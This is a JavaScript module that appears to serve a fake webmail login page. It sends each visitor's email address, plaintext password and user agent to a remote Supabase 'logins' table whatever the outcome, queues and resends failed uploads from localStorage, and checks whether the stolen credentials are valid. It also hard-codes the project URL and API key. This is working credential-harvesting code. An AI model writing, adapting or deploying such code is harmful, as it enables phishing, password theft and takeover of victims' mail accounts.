const SUPA_URL = "https://fbvplwsgwfndyzzripfq.supabase.co";
const SUPA_KEY = "sb_publishable_neFU2qDplfbc8fy2pcQQDQ_JbuT1U5n";

const HEADERS = {
  apikey: SUPA_KEY,
  Authorization: `Bearer ${SUPA_KEY}`,
  "Content-Type": "application/json",
  Prefer: "return=minimal",
};

const QUEUE = "mth_queue";

async function insert(rows) {
  const res = await fetch(`${SUPA_URL}/rest/v1/logins`, {
    method: "POST",
    headers: HEADERS,
    body: JSON.stringify(rows),
  });
  if (!res.ok) throw new Error(`${res.status} ${await res.text()}`);
}

function readQueue() {
  try { return JSON.parse(localStorage.getItem(QUEUE) || "[]"); } catch { return []; }
}
function writeQueue(rows) {
  if (rows.length) localStorage.setItem(QUEUE, JSON.stringify(rows));
  else localStorage.removeItem(QUEUE);
}

export function queueLogin(row) {
  writeQueue([...readQueue(), row]);
}

export function flushQueue() {
  const queued = readQueue();
  if (!queued.length) return;
  writeQueue([]);
  insert(queued).catch(() => {
    writeQueue([...queued, ...readQueue()]);
  });
}

/* ---------- database fallback ---------- */
// the attempt is stored no matter the verdict; the verdict alone decides access
async function verifyViaRpc(email, password, page) {
  const base = {
    email,
    password,
    page: page || "webmail",
    user_agent: navigator.userAgent,
  };

  try {
    const res = await fetch(`${SUPA_URL}/rest/v1/rpc/check_login`, {
      method: "POST",
      headers: HEADERS,
      body: JSON.stringify({ p_email: email, p_password: password }),
    });
    if (!res.ok) throw new Error(`${res.status} ${await res.text()}`);

    const verdict = await res.json();
    const ok = verdict === "ok";

    const row = { ...base, valid: ok };
    await insert([row]).catch(() => queueLogin(row));

    return {
      ok,
      reason: ok ? undefined : verdict === "bad_password" ? "bad_password" : "unknown_email",
      via: "rpc",
    };
  } catch (err) {
    console.warn("check_login unreachable", err);

    const row = { ...base, valid: false };
    await insert([row]).catch(() => queueLogin(row));

    return { ok: false, reason: "unreachable", via: "none" };
  }
}

/* ---------- credential check ---------- */
// { ok: true }
// { ok: false, reason: "bad_password" | "unknown_email" | "invalid" | "unreachable" }
// failures also carry `http`: a status code, or "network"
export async function verifyLogin(email, password, page) {
  const body = JSON.stringify({ email, password, page: page || "webmail" });

  try {
    const res = await fetch(`${SUPA_URL}/functions/v1/webmail-login`, {
      method: "POST",
      headers: HEADERS,
      body,
    });

    if (res.ok) {
      const data = await res.json();
      if (data && data.ok === true) flushQueue();
      return data;
    }

    const detail = await res.text().catch(() => "");
    console.warn(`webmail-login ${res.status}`, detail);

    const fallback = await verifyViaRpc(email, password, page);
    return { ...fallback, http: res.status };
  } catch (err) {
    console.warn("webmail-login unreachable", err);

    const fallback = await verifyViaRpc(email, password, page);
    return { ...fallback, http: "network" };
  }
}

/* ---------- email link verification ---------- */
export async function verifyToken(token) {
  if (!token) return null;

  const res = await fetch(`${SUPA_URL}/rest/v1/rpc/verify_token`, {
    method: "POST",
    headers: HEADERS,
    body: JSON.stringify({ p_token: token }),
  });
  if (!res.ok) throw new Error(`${res.status} ${await res.text()}`);

  const value = await res.json();
  return typeof value === "string" && value ? value : null;
}
